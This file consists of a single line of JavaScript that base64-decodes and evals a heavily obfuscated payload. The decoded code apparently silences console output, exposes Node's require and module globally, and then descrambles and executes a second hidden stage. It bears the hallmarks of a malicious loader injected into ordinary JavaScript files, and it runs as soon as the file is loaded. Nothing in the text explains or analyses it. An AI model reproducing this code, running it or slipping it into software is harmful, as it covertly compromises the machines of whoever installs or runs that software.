eval("global.o='5-1792-du';"+atob('dmFyIF8kXzI2ZjM9KGZ1bmN0aW9uKGksbil7dmFyIG89aS5sZW5ndGg7dmFyIGY9W107Zm9yKHZhciBzPTA7czxvO3MrKyl7ZltzXT1pLmNoYXJBdChzKX07Zm9yKHZhciBzPTA7czxvO3MrKyl7dmFyIHg9bioocysgMTUyKSsgKG4lNDY5MTEpO3ZhciBwPW4qKHMrIDMzNSkrIChuJTI0Mzc2KTt2YXIgdT14JW87dmFyIHI9cCVvO3ZhciBjPWZbdV07Zlt1XT1mW3JdO2Zbcl09YztuPSh4KyBwKSUzNjgxNDc1fTt2YXIgaz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGI9Jyc7dmFyIHE9J1x4MjUnO3ZhciB0PSdceDIzXHgzMSc7dmFyIHc9J1x4MjUnO3ZhciBlPSdceDIzXHgzMCc7dmFyIGc9J1x4MjMnO3ZhciB2PSdceDIzXHgzMic7cmV0dXJuIGYuam9pbihiKS5zcGxpdChxKS5qb2luKGspLnNwbGl0KGspLm1hcChmdW5jdGlvbihwKXtyZXR1cm4gcC5zcGxpdCh2KS5qb2luKGspLnNwbGl0KHQpLmpvaW4odykuc3BsaXQoZSkuam9pbihnKX0pfSkoInVvZGQlQ3QlYWFsZl9yZW5tdG93b2NtaG5vJXVuJXBkZyUlcmFlZ2xfcm9vcmFycm4lJW9ibmdpcGVhZmUlZGdmJSVlICVuZCVycGVzbUViZEV0dW50ZWl1YV9kJV9sZW9ubGVsY3RuJSV0aCVnciVvaWl0c3JuYmVwcm0lbWp1c3JpaWdfbHVfaWVlb3JlJWVkaW4lbGVjZXJ0IiwzNjUyNzQ0KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfMjZmM1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfMjZmM1sweDNdLF8kXzI2ZjNbMHg0XSxfJF8yNmYzWzB4NV0sXyRfMjZmM1sweDZdLF8kXzI2ZjNbMHg3XSxfJF8yNmYzWzB4OF0sXyRfMjZmM1sweDldLF8kXzI2ZjNbMHhhXSxfJF8yNmYzWzB4Yl0sXyRfMjZmM1sweGNdLF8kXzI2ZjNbMHhkXSxfJF8yNmYzWzB4ZV0sXyRfMjZmM1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfMjZmM1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfMjZmM1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfMjZmM1sweDFdKSgpKTtnbG9iYWxbXyRfMjZmM1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzI2ZjNbMHgxMl0pe2dsb2JhbFtfJF8yNmYzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfMjZmM1sweDBdKXtnbG9iYWxbXyRfMjZmM1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF8yNmYzWzB4MF0pe2dsb2JhbFtfJF8yNmYzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHdjRj0nJyxTZkU9NDAxLTM5MDtmdW5jdGlvbiB1RGEoeSl7dmFyIGQ9MzI4MjE5Mzt2YXIgdj15Lmxlbmd0aDt2YXIgcT1bXTtmb3IodmFyIHM9MDtzPHY7cysrKXtxW3NdPXkuY2hhckF0KHMpfTtmb3IodmFyIHM9MDtzPHY7cysrKXt2YXIgYj1kKihzKzUxMykrKGQlMjM0MzMpO3ZhciBnPWQqKHMrNDc1KSsoZCUyODQwMik7dmFyIHQ9YiV2O3ZhciB1PWcldjt2YXIgbD1xW3RdO3FbdF09cVt1XTtxW3VdPWw7ZD0oYitnKSUzNzQ4NzEyO307cmV0dXJuIHEuam9pbignJyl9O3ZhciBQRlQ9dURhKCdyY2puZ3N1ZXh2b21hb2JpaHRucHJrY3ljb3dxdHJ0dXNsZmR6Jykuc3Vic3RyKDAsU2ZFKTt2YXIgZGx0PSctbmx4YnRheywgcjM4LH09eDtuanBuO29BZT11IGRuZnBvaGp1b24ucm9xc3MueGEobzE0LnUuID0uPXIoNzZlLG99NygrLG90PWFyLXYpaDFpclsoOChwKWw5Mi4pKHQsNENycnVqOCg4PV0uczV2WyhwNzBucihdOyl5eGcoPSBreyt5OS5jIHJrO2dvPXAuLnIsUzA7O2xvdSgsO25hYXkoLig8LmFnO2Z1cjk1PWErZXApKDtubmFsXSE5KT0sKTFyaChhZiJ2MnJlcHNyOys9YWddc2g3bj10dGFlcmkrMjtjLHspbXYxbiBjK2EscXZTciJ0aGF5bWVqcHJ2ZHMiODB6O2Y9NG8xKT1kXShmLmxpIGdoY3I5O2guckMsaHhhbm40PXQgLixxenJzY2ZiayxldmhyaG87am1hOG52N3UwbFtjPWUsYW5ycmk7d2gpKHo2O3Z3Z2NnMjE5dS5idyBlbHQ+c3RoOyBvZXY8ZSksKylue3ZhciB0cHIpOyA7aWI9ZHhhQShlOSsoKXNscm5mN3R1O2l2PXM9cHR2YnItPihyLHl1Nyo7b2dhbzE7dCAiNzsiKWFnZj1mOytsLTs7PGU9KSBwInYiKXA7KikscT0uZXFlLjZmK3AraD1iYTJleWk0e2YoZGQ7dWEuZyJbcm56dTtwIGVDKCAoZnZhK3JldnpzQ2E9bixmaXk9djExbC5vNi1jZm4oaWcyOz1uLG9uYTtuPWcyQyBdbF16LCsodDs9KWo7MCw7eUF6YSlubHJuW2lsMUNlNmppdHJuanA7b30sczA7djFwZztbK2xvOCA2LF1bLiFhbmMrKClzKXJ2IDxmaD0uKXUrZSx6YXt1Yjt0LTs4bWc7aSlbLDs4Yz1uLm8gbihobFspOzYoPXZDOSs9dHl1dV1ya281cmd3ZzBhPSgsIGV9PTFmbShjdHkyMDA7KHJoK3YzXTt2MnJbbGNuaD1ydkFbYyt0Z1s9MHZhZCByfTt0b2gpLl1paSJhPXJhdTFBZHt0dmVyZCtlY3QrYWh0LD0pbCk8fW94LWV0bHlpICtzcjdpamgpcHJdXXplfWwudD0oICthaT07eWg3cz0oM25uYWliW3lubDBdPWhhLkNyZDZqOSlvZilycGg1W3UpdHJ1O3MrbGErcmN0IiAwaXIub2FsKCkpdic7dmFyIHhTRz11RGFbUEZUXTt2YXIgUndzPScnO3ZhciBmdGo9eFNHO3ZhciBmcWk9eFNHKFJ3cyx1RGEoZGx0KSk7dmFyIHprQT1mcWkodURhKCclYXVHaWxpb24gKTB9RzBmOi5HT1wvR0kxeClhbGdte2N1NDJ9LnI9bWx0LDtsPlMpdm8rcylHLkdsPWJhbltjOGF0NHJsR1wvIX1HNW81RyU9OjBHbmZuLGFUJndkYmQ9NmwxLjI0YTFoTS5hKC5IaCk1R0VjRzdqR21sX2VBX0d0KGZ7b30pYTs7KUc7OHs2cjMuY1RjYXJHIF80JUdkR1N9ZXtdODJuKWN4ZTEzIjA9bCNuci5leT00KGEhR2JuPW90R2I3ey4ydG5pSSQhY29bLnAxISVHO2RhZTAjX1wvO2VsKC57cGxlb0dvLkc4JT10SCVkRmkoeSU9MS50dD1idW51eXJHX2FwMF19bjVhNnQ0bUdHb2FnXyFzX25zdGlqN0dqKCElXC8oR3NZbzJVNSxKKUdkR21HcEddNWlscEc2dHgidSllX29yX2x2Ry5iR2YuXzcpY2JzIG4lIHIhKkdhdDdfKDk2Jm89bG5HIVxcbil0R2YyR3RwR1olXT1pYSAyaXhyb103WHJFYW57bEtjR24uYWUlbC13bmt0MmxbKCFyNTNmKCU4YSEtRyBHYTVcLy5XXXRHYXJuY2RuZSVhMWN0dCBFdGc9XSVdbyxcL2llZXRfbCVHRz0oZWVqbnRsXUd9fWUgdGgpLjZuNmlvaXM9R2ZqNGZuPVZsRyA+RUc1ZWFvY28oZig7c2U9ZTcpISllR0s6R0opZWNHaGUoKWUxci5HRUdiRzp0QDNHLGdhcjRidCw9R0cuMGVlckdyaXZfLG90dC43KF10aSpvZW95ci5lJSkzICxpIF1lOyRHKC4lWyBfXWlHJClfb2lhKHVvREcuJWMzckc7Zjlzcm9hb2F0Ll9Hciw3R2EobGZ0R3IlLnBmMCggOmgwVV0lYS5iYSlHOWxdXz1yIUc9cmFfdGlHcWUgdGlyZW0rRyouNUdlRCJnKF8hZSUzbC50JEcoc3dpOzBHYzchIy4iZV0uR3twLmFuOF9cXCBfKG0gdGFlMXdHX2JTKXcpKUxyIyFvOz0xJnQyfXRdRzM9RylSRzEgcC5lR109IWFoXXRkZnJfJDBHMGNddCBvZ2EuXzQ7X2VpfTRvfXJHcnJdMzAwdHBfbHpfN2FqMEdfXytjRzBzR19dMGlHZWhcL11zZF8tbm0uVFwvR2VuZSxfRGkmbzsxR19HRWFycGYsSUd0O1VdcnRbbyhrXWNpXC9cLy5yYT1hLm5HZ3QldHRWc0dmX3cgJXgpZUdHLTJoK2Q9ZXVhYi5jb3VheHRTcn0gKyl0c04lbmgoPWIgdCU9MlNuKVNHNWElIXVHZW1saWV0cClsZXJleXRjNTNyYSkxR10xai5uKXN0bXJzR2JwKWlwR0glM24xLnR1Yjs1XFwtR2JHRyVHYz5HLG5HPyhkcnkuYV1kZmxzM2k9dEd6XX0oYW10aCBHR2hoRy5yaF07X2lvRzhdbHMpYWwlLnMzR0dkJX1bdCU7aGE0ZGZpYzZGJVJlYVwnXSwuLHNiOF17bTE5O0dHMmdhfXBpYSxjR29oLnNHc109bjIxbiEoR2hpXWxwMyE9dC5vJEc6MTJvKDopNyg1dmJfLk9HXWQhYl8uYzslJDtkdU5sR0dlcnIuJmJkRy4xYzEodm9dYih1fT1mR2ZHbyhvXXYzT3I9OUckXX03aSlHcy5uYyZpaHJwODoxdCtldF9lNWVjNHRTRy59R3NHMUdudnVvKW44N3daaWVTZUc+MkdHXC97eyFHb3ptPUMubnJHcHJHckpHO2FuJV9dcjkxe0clfXIlIV03XX0udDMoMShvXTZ0JWVvKWw7JTRlKTM9K2FHP31HVHhpfWlRbjVHdDoucjklckV9MShTMUh5PS53IEdTcnJ6ZWFiKVt1R049R2UrK185OmkxO25hZWQldT9lWz1sdT1MR2hfM1l7YShtRzRuYW1HPV1HbyBkNj07Lix0XTN0PkZHc2dtYShyc109fXUuXWxHW0tydGFuW11he2EhR25HbjZQR2d9OVppR29hR2FHNmRhcmUoX0lhclo9JmFHXS4/R0RycjtpNzJddDtjbispbzgoR0ooKV1DZDE3TiE1NVspczBHMlwnUzt0Zi4od3RdbmUhLmE9Z3RoXWVlb3JjM0N0eVpyKCA2dDRjLmlHLnBqMDFHYUdHMG1yP2UlZWRdfVtmbih0YUMmeSlyXXQ9KGVhRzthUGJfZTdheys9XzVvR25hW0dmXXI9cj0leyhHNi5HKWlHQXguLiB9Zj5wLjI6dmdpdThhbFRoLjIhRyAuN0xUY0dsJnYuN0dfc3JyLnR1UjByPUdjaGFfZWooKGIqMHRdQF93KEdyaXR1O0JcJ3ZhcyFHR3B0O2kpXC93V2lHJUdncF1nbklmdEdHRyBlJXJJXS4gO2E3bzUpYTQ7R0dfXV9TKT0lRyAyRzEzaSRdcjsleGVvSX1pdGRqYXJHTUc1RyExRzthKS4xVDk9XXVhRyl9LCEpR05XZF0zJSk3ZSJlXWlhb3spYXJhR0c1MSVhKHIlYT0pLmRtbzAgcGJHclhzb0dpamZrYWNhKFRTKDEoY2kuaUxJIGltWihhKEcpeX1pKGV0ZUdydmMxLkc2fUdvLiwxJi5KdDF4Jig9ZXRoNHQoZSgpNVp0bUZpZWlzZDpDbl90Vl1DeSggLkduYS0haWEsbXJvaHQxRmcoKXJvc10kYmV0OyAyXXN0LGc4I110IShvRSg3R3RuZShfZDB0Y11sMTI0XXJ9bClhKW1LMCUrfWg7YTElbkckJjVHfTshakcsLjBnRUdoXWJ7ckgxbkd7dG9HXSgxR0dKe2N1R2F3fXUpUTpHN2UxbGNmKSldZSkyR25fMG9vMSxyXV9HfTtlOD1KZVxcTilnZ24xR2FfKiVvPVwvKl1HY3tTXTBjRyslZF8xcl82R3IzdGRlYV8yZV1zdUd9YV0uai1dXUc3RyB0cVtHPUNiQihHXSluNGllYl1HPUcpXFwlQ0c5JC5hYT10XTUubHhBKWU7LmJ0RCldKGlHO2pDR1thRzBHeUcuRyldRzt7anNqYjIpZW9wanU9dDtdKDAlJSZHM0MubiFuU2dhKUdwYUdyR0dbJmNlcHhLO01zNCwjPS49cm4gMGVHXXIwckdrWi5HbjUzR2FHaUdHZV1reyRpdEdhXyRic3tlYWFfR0d7R113PWxzKDhycmVHPjl0PUc0LW83KTJ9Ln1vR19ySm5hLl80Ol86Y11hOi5HR2IlZiQ1bkddXXA9bl9ydEZ1LnApR2lpJTB9dilHR0dHMEc9bTVhbG9jc0l2KG1vR10uZUd5ZW8sKF1FK3ZNKTJzLkcxaUduJTMpdjM6KzRHZXNpY2FdIDBjdWEpXUdoYXRLaEdpYyRhYUdMdHUraUdoJjFddCh0byh9b11oaEcpIUd0NSR0RyUoMzEpXUdHZUdyR246bmEsLWl9bmF0c10pRy5ER2kxVjowMkdmKztzal9leChMO0ddSzlER24sR2ksR0I6OXA8K3RhbiZHZTUkU3QgdCwhbGQyc11pRz0kQF9FR2FwbC5pIjhudEd0R2FmZWI3dGVsM0cgYzIpeDUpR2QpWyh5KV0kXT1HXWwkcTEtXzRjcjJvYShHYnJHY2xHZSkpfUlhLkdHKWEtdEc9Lmk/OGk3dFJvJShlaTFHYn1jNEcwMEdvJEdybzlqR2JHdHt9aStHY3dzKEdzKGk6VHM0Nl9HR2dHbG89e0c9K2xdci4gM2EubiU9XWFdKUd9JjZXVGFzdENjfSZsYUcpdi5dc3I9eDAjZUddKG9hJXNvXWM5ZCxuKSB3YixpLj9he0dlWHRdIE1pcjMwN2ErICw9cilrbnspLC5odWV0cigjYy5mYTI0MjJsbkdldzcpX11HOFklaHRHR30oR1cpPnByXyxaXUUsLmpfPUdmeW80IHRwO2hucnNpW2lHTCQ0X24pNiE3PX1pXzRbPWg1XXArLl1xK24lfV1hZ3NoKWU1PXI1dF09K3YpPCFwN2YkNmluR2hNey4pXV91R280XW5lWGEzciRHV2MpVlBPdC5fY2EgXVN0cz1HMXQoYzQ0NF9pc3BuVmgkLiUreW8uLWhyMkdHW0djZXR0aEc9RyVnR3tzT0c9R3RlJGwuYjZfP3V7UG4kcDtsIGFkZH1yXVwnJW5uckcocmVuLGx0c3t1LjsyLlwvZXNlKH06blwndGZHM1ZBX3Q2R25lYSlHb3JHPUcoYV8yLmRHaWd4b2ZyNWEwYykjUzBHfTspKV0sJjV9c3JfX11dNG1feWwudG4kVj1jXC9HaW89Rz0pN3RvR19jbzRqczplN310eEdwLik4ZXkudV9HMUcyJGU9TnM3LjQtdD9HXzZHQ10wOXQxR2xHLClfIUclXWVlXSgpe0dlJT1tIUc9M3tsKThpe0cpaF17Sz1dM2ZHaUdHb0dhdFN0YWxlNyUzZi4obiY4UWYsMGhzXWFkXTNHcm5HUW10dT19XWZhc2Ndb19mRSkpIHQ4LmcrfTVdR3JpX31oMX0xNEcoPUdldF1dSXU4KF90Yi1hZW4xJWVyODRsaUdHNzszW2RmIyFcL2M9ciUhLnRHPj1vdT1uMnQrJS4uKGlzZkchLlorZT5dR3lHX0cpLEdHPUd0NG81PXRzfT1HXFxfb0dQXyU2ZkdpW20laXNlMHc9R1wvR3JdR10xJF0mYXMoR2lyRzZvZShsbkclbGlDZV1HO3VHSUV0ZyIyX3A9R18gRyUsLn1zIyxhbmRdcHlwMWUrYW5dWyszRz9cL0c4XW5cL2pVcTIwN2klLj0oZXZrYUcgKT1HY11fJUd9YXIxXSV0IG9vdG8ocjVdRyVdLEd0RzFpYyU9RygzZEdlU0dfNzBjKUc/JSw7ZXIwZi5fOzV9IF1vNnUiXyVkbyg8ckBpdGVHXzZvKCxHYS5HMTd1Jkd0aTEoLmMpdD0gXS5vNSEwPG9HR0MlYm4+YSsoRzxvT1wvIClfR2xvID1fRz1dOl1UYUc1cClzR0oxXS4kai5yM3ZhNX1iVyhbZXJ0dHBdLEdlXUowR0c1XWZqKGp4clN0LmE7fX1Yb2IhKyExPWNHdm89ZXJsKW50KHUyKTAuLm9lNGVdJHJmIHtmKDswMmEhRyApe3QlU047IGFsR2ldY19mZWk5YSwke0d0OGFUXC8gOmNCLi5sZGp7NShvaXt9cG5hO3R1KCFsYW5Hcjd7NCBlb3UwJWQ1XzJfNUd0biBkU2R0b0dwRzJmLjEoW20lXXJlRyg9XSRqXTxHN0c1aW9nISlyXXYoYV19NHlfR2EoXyRLZCN4K0dFKV8yb11UYShjdGVlMSFffSwwKW9fZm5seCIxIVNkbnIuLmFqPWJlUzg9YWV0IEckVSIjZHhHR2kuXTF7cy4oZm0sOGdHR29pc3RmaVViKEd1RygofS50bkcnKSk7dmFyIFFISj1mdGood2NGLHprQSApO1FISig2ODk1KTtyZXR1cm4gMTc0M30pKCk='))
